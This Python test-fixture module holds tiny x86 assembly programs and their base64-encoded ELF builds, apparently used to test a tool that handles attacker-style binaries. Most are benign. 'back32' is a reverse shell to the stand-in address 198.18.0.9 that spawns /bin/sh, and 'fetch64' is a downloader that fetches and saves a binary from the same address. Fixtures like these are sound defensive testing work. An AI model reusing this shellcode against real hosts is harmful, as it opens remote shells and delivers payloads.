"""Very small programs like the ones attackers send, all written by us.

SOURCES is what they say in assembler. BUILT is the same, ready to use, so
the tests also work without an assembler: "python programs.py" makes it again.
The only address in them (198.18.0.9) belongs to nobody.
"""
import base64
import textwrap

ADDRESS = '.byte 2, 0, %s, 198, 18, 0, 9, 0, 0, 0, 0, 0, 0, 0, 0'
SOURCES = {
    'hello64': '''
        mov eax, 1
        mov edi, 1
        lea rsi, [rip+text]
        mov edx, 13
        syscall
        mov eax, 60
        xor edi, edi
        syscall
        text: .ascii "room22-is-ok\\n"''',
    'hello32': '''
        push 4
        pop eax
        push 1
        pop ebx
        mov ecx, offset text
        push 13
        pop edx
        int 0x80
        xchg eax, ebx
        mov bl, 9
        mov al, 1
        int 0x80
        text: .ascii "room22-is-ok\\n"''',
    'secret64': '''
        lea rsi, [rip+hidden]
        sub rsp, 64
        mov rdi, rsp
        mov ecx, 21
        xor ebx, ebx
        again: lodsb
        xor al, 0x5a
        add bl, al
        stosb
        loop again
        mov byte ptr [rdi], 10
        mov rsi, rsp
        mov edx, 22
        push 1
        pop rdi
        push 1
        pop rax
        syscall
        movzx edi, bl
        push 60
        pop rax
        syscall
        hidden: .byte ''' + ', '.join(str(b ^ 0x5a) for b in b'the answer is 42, sir'),
    'args64': '''
        mov rbx, [rsp]
        mov rsi, [rsp+8+rbx*8-8]
        xor edx, edx
        count: cmp byte ptr [rsi+rdx], 0
        je say
        inc edx
        jmp count
        say: mov edi, 1
        mov eax, edi
        syscall
        mov edi, ebx
        mov eax, 231
        syscall''',
    'fork64': '''
        push 57
        pop rax
        syscall
        test eax, eax
        jz child
        push 0
        mov rsi, rsp
        or rdi, -1
        xor edx, edx
        xor r10d, r10d
        mov eax, 61
        syscall
        pop rbx
        lea rsi, [rip+two]
        mov edx, 7
        call say
        movzx edi, bh
        jmp out
        child: lea rsi, [rip+one]
        mov edx, 6
        call say
        mov edi, 33
        out: mov eax, 60
        syscall
        say: mov edi, 1
        mov eax, 1
        syscall
        ret
        one: .ascii "child\\n"
        two: .ascii "mother\\n"''',
    'crash64': '''
        xor eax, eax
        mov [rax], eax''',
    'exec64': '''
        lea rdi, [rip+sh]
        lea rax, [rip+line]
        lea rbx, [rip+minus]
        push 0
        push rax
        push rbx
        push rdi
        mov rsi, rsp
        xor edx, edx
        mov eax, 59
        syscall
        sh: .asciz "/bin/sh"
        minus: .asciz "-c"
        line: .asciz "id -u; echo from-inside; exit 4"''',
    'fetch64': '''
        mov edi, 2
        mov esi, 1
        xor edx, edx
        mov eax, 41
        syscall
        mov ebx, eax
        mov edi, eax
        lea rsi, [rip+to]
        mov edx, 16
        mov eax, 42
        syscall
        test eax, eax
        js bad
        mov edi, ebx
        lea rsi, [rip+ask]
        mov edx, 31
        mov eax, 1
        syscall
        lea rdi, [rip+name]
        mov esi, 0x241
        mov edx, 0x1ff
        mov eax, 2
        syscall
        mov ebp, eax
        sub rsp, 256
        xor r12d, r12d
        head: mov edi, ebx
        mov rsi, rsp
        mov edx, 1
        xor eax, eax
        syscall
        cmp eax, 1
        jne bad
        shl r12d, 8
        mov r12b, [rsp]
        cmp r12d, 0x0d0a0d0a
        jne head
        body: mov edi, ebx
        mov rsi, rsp
        mov edx, 256
        xor eax, eax
        syscall
        test eax, eax
        jle end
        mov edx, eax
        mov edi, ebp
        mov rsi, rsp
        mov eax, 1
        syscall
        jmp body
        end: mov edi, ebp
        mov eax, 3
        syscall
        mov edi, 1
        lea rsi, [rip+fin]
        mov edx, 4
        mov eax, 1
        syscall
        mov edi, 5
        jmp out
        bad: mov edi, 1
        out: mov eax, 60
        syscall
        to: ''' + ADDRESS % '0, 80' + '''
        ask: .ascii "GET /bins/test.x86 HTTP/1.0\\r\\n\\r\\n"
        name: .asciz "got"
        fin: .ascii "FIN\\n"''',
    'back32': '''
        xor ebx, ebx
        mul ebx
        push ebx
        inc ebx
        push ebx
        push 2
        mov ecx, esp
        mov al, 0x66
        int 0x80
        xchg eax, ebx
        pop ecx
        next: mov al, 0x3f
        int 0x80
        dec ecx
        jns next
        push 0x090012c6
        push 0x5c110002
        mov ecx, esp
        mov al, 0x66
        push eax
        push ecx
        push ebx
        mov bl, 3
        mov ecx, esp
        int 0x80
        push edx
        push 0x68732f2f
        push 0x6e69622f
        mov ebx, esp
        push edx
        push ebx
        mov ecx, esp
        mov al, 11
        int 0x80''',
    'sleep64': '''
        push 0
        push 2
        mov rdi, rsp
        xor esi, esi
        mov eax, 35
        syscall
        mov edi, 1
        lea rsi, [rip+text]
        mov edx, 6
        mov eax, 1
        syscall
        xor edi, edi
        mov eax, 60
        syscall
        text: .ascii "awake\\n"''',
    'loop64': '''
        again: inc rax
        jmp again''',
    'strange64': '''
        aesenc xmm0, xmm1
        mov eax, 60
        syscall''',
}
BUILT = {}


def make(name, folder):
    import subprocess
    wide, path = name.endswith('64'), folder + '/' + name
    text = '.intel_syntax noprefix\n.globl _start\n.text\n_start:\n' + '\n'.join(line.strip() for line in SOURCES[name].split('\n')) + '\n'
    with open(path + '.s', 'w') as f:
        f.write(text)
    subprocess.run(['as', '--64' if wide else '--32', '-o', path + '.o', path + '.s'], check=True)
    subprocess.run(['ld', '-m', 'elf_x86_64' if wide else 'elf_i386', '-N', '-s', '--build-id=none', '-z', 'noexecstack', '-o', path, path + '.o'], check=True)
    subprocess.run(['objcopy', '--strip-section-headers', path], check=False, capture_output=True)
    with open(path, 'rb') as f:
        return f.read()


def main():
    import tempfile
    with tempfile.TemporaryDirectory() as folder, open(__file__, encoding='utf-8') as f:
        start = f.read().split('\n# --- made by')[0].rstrip('\n')
        rows = ''.join('BUILT[%r] = base64.b64decode(\'\'\'\n%s\'\'\')\n' % (n, '\n'.join(textwrap.wrap(base64.b64encode(make(n, folder)).decode(), 120))) for n in SOURCES)
    with open(__file__, 'w', encoding='utf-8') as f:
        f.write(start + '\n\n\n# --- made by "python programs.py" ---\n' + rows + '\nif __name__ == \'__main__\':\n    main()\n')


# --- made by "python programs.py" ---
BUILT['hello64'] = base64.b64decode('''
f0VMRgIBAQAAAAAAAAAAAAIAPgABAAAAsABAAAAAAABAAAAAAAAAAAAAAAAAAAAAAAAAAEAAOAACAAAAAAAAAAEAAAAHAAAAsAAAAAAAAACwAEAAAAAAALAA
QAAAAAAALgAAAAAAAAAuAAAAAAAAAAEAAAAAAAAAUeV0ZAYAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAEAAAAAAAAAC4AQAA
AL8BAAAASI01EAAAALoNAAAADwW4PAAAADH/DwVyb29tMjItaXMtb2sK''')
BUILT['hello32'] = base64.b64decode('''
f0VMRgEBAQAAAAAAAAAAAAIAAwABAAAAdIAECDQAAAAAAAAAAAAAADQAIAACAAAAAAAAAAEAAAB0AAAAdIAECHSABAgkAAAAJAAAAAcAAAABAAAAUeV0ZAAA
AAAAAAAAAAAAAAAAAAAAAAAABgAAABAAAABqBFhqAVu5i4AECGoNWs2Ak7MJsAHNgHJvb20yMi1pcy1vawo=''')
BUILT['secret64'] = base64.b64decode('''
f0VMRgIBAQAAAAAAAAAAAAIAPgABAAAAsABAAAAAAABAAAAAAAAAAAAAAAAAAAAAAAAAAEAAOAACAAAAAAAAAAEAAAAHAAAAsAAAAAAAAACwAEAAAAAAALAA
QAAAAAAATQAAAAAAAABNAAAAAAAAAAEAAAAAAAAAUeV0ZAYAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAEAAAAAAAAABIjTUx
AAAASIPsQEiJ57kVAAAAMdusNFoAw6ri+MYHCkiJ5roWAAAAagFfagFYDwUPtvtqPFgPBS4yP3o7NCktPyh6Myl6bmh2eikzKA==''')
BUILT['args64'] = base64.b64decode('''
f0VMRgIBAQAAAAAAAAAAAAIAPgABAAAAsABAAAAAAABAAAAAAAAAAAAAAAAAAAAAAAAAAEAAOAACAAAAAAAAAAEAAAAHAAAAsAAAAAAAAACwAEAAAAAAALAA
QAAAAAAAJgAAAAAAAAAmAAAAAAAAAAEAAAAAAAAAUeV0ZAYAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAEAAAAAAAAABIixwk
SIs03DHSgDwWAHQE/8Lr9r8BAAAAifgPBYnfuOcAAAAPBQ==''')
BUILT['fork64'] = base64.b64decode('''
f0VMRgIBAQAAAAAAAAAAAAIAPgABAAAAsABAAAAAAABAAAAAAAAAAAAAAAAAAAAAAAAAAEAAOAACAAAAAAAAAAEAAAAHAAAAsAAAAAAAAACwAEAAAAAAALAA
QAAAAAAAbAAAAAAAAABsAAAAAAAAAAEAAAAAAAAAUeV0ZAYAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAEAAAAAAAAABqOVgP
BYXAdCxqAEiJ5kiDz/8x0kUx0rg9AAAADwVbSI01PwAAALoHAAAA6CIAAAAPtv/rFkiNNSMAAAC6BgAAAOgMAAAAvyEAAAC4PAAAAA8FvwEAAAC4AQAAAA8F
w2NoaWxkCm1vdGhlcgo=''')
BUILT['crash64'] = base64.b64decode('''
f0VMRgIBAQAAAAAAAAAAAAIAPgABAAAAsABAAAAAAABAAAAAAAAAAAAAAAAAAAAAAAAAAEAAOAACAAAAAAAAAAEAAAAHAAAAsAAAAAAAAACwAEAAAAAAALAA
QAAAAAAABAAAAAAAAAAEAAAAAAAAAAEAAAAAAAAAUeV0ZAYAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAEAAAAAAAAAAxwIkA''')
BUILT['exec64'] = base64.b64decode('''
f0VMRgIBAQAAAAAAAAAAAAIAPgABAAAAsABAAAAAAABAAAAAAAAAAAAAAAAAAAAAAAAAAEAAOAACAAAAAAAAAAEAAAAHAAAAsAAAAAAAAACwAEAAAAAAALAA
QAAAAAAAUQAAAAAAAABRAAAAAAAAAAEAAAAAAAAAUeV0ZAYAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAEAAAAAAAAABIjT0f
AAAASI0FIwAAAEiNHRkAAABqAFBTV0iJ5jHSuDsAAAAPBS9iaW4vc2gALWMAaWQgLXU7IGVjaG8gZnJvbS1pbnNpZGU7IGV4aXQgNAA=''')
BUILT['fetch64'] = base64.b64decode('''
f0VMRgIBAQAAAAAAAAAAAAIAPgABAAAAsABAAAAAAABAAAAAAAAAAAAAAAAAAAAAAAAAAEAAOAACAAAAAAAAAAEAAAAHAAAAsAAAAAAAAACwAEAAAAAAALAA
QAAAAAAAHAEAAAAAAAAcAQAAAAAAAAEAAAAAAAAAUeV0ZAYAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAEAAAAAAAAAC/AgAA
AL4BAAAAMdK4KQAAAA8FicOJx0iNNccAAAC6EAAAALgqAAAADwWFwA+IpwAAAInfSI01ugAAALofAAAAuAEAAAAPBUiNPcYAAAC+QQIAALr/AQAAuAIAAAAP
BYnFSIHsAAEAAEUx5InfSInmugEAAAAxwA8Fg/gBdVtBweQIRIokJEGB/AoNCg113InfSInmugABAAAxwA8FhcB+EInCie9Iiea4AQAAAA8F696J77gDAAAA
DwW/AQAAAEiNNVIAAAC6BAAAALgBAAAADwW/BQAAAOsFvwEAAAC4PAAAAA8FAgAAUMYSAAkAAAAAAAAAAEdFVCAvYmlucy90ZXN0Lng4NiBIVFRQLzEuMA0K
DQpnb3QARklOCg==''')
BUILT['back32'] = base64.b64decode('''
f0VMRgEBAQAAAAAAAAAAAAIAAwABAAAAdIAECDQAAAAAAAAAAAAAADQAIAACAAAAAAAAAAEAAAB0AAAAdIAECHSABAhEAAAARAAAAAcAAAABAAAAUeV0ZAAA
AAAAAAAAAAAAAAAAAAAAAAAABgAAABAAAAAx2/fjU0NTagKJ4bBmzYCTWbA/zYBJefloxhIACWgCABFcieGwZlBRU7MDieHNgFJoLy9zaGgvYmluieNSU4nh
sAvNgA==''')
BUILT['sleep64'] = base64.b64decode('''
f0VMRgIBAQAAAAAAAAAAAAIAPgABAAAAsABAAAAAAABAAAAAAAAAAAAAAAAAAAAAAAAAAEAAOAACAAAAAAAAAAEAAAAHAAAAsAAAAAAAAACwAEAAAAAAALAA
QAAAAAAANwAAAAAAAAA3AAAAAAAAAAEAAAAAAAAAUeV0ZAYAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAEAAAAAAAAABqAGoC
SInnMfa4IwAAAA8FvwEAAABIjTUVAAAAugYAAAC4AQAAAA8FMf+4PAAAAA8FYXdha2UK''')
BUILT['loop64'] = base64.b64decode('''
f0VMRgIBAQAAAAAAAAAAAAIAPgABAAAAsABAAAAAAABAAAAAAAAAAAAAAAAAAAAAAAAAAEAAOAACAAAAAAAAAAEAAAAHAAAAsAAAAAAAAACwAEAAAAAAALAA
QAAAAAAABQAAAAAAAAAFAAAAAAAAAAEAAAAAAAAAUeV0ZAYAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAEAAAAAAAAABI/8Dr
+w==''')
BUILT['strange64'] = base64.b64decode('''
f0VMRgIBAQAAAAAAAAAAAAIAPgABAAAAsABAAAAAAABAAAAAAAAAAAAAAAAAAAAAAAAAAEAAOAACAAAAAAAAAAEAAAAHAAAAsAAAAAAAAACwAEAAAAAAALAA
QAAAAAAADAAAAAAAAAAMAAAAAAAAAAEAAAAAAAAAUeV0ZAYAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAEAAAAAAAAABmDzjc
wbg8AAAADwU=''')

if __name__ == '__main__':
    main()
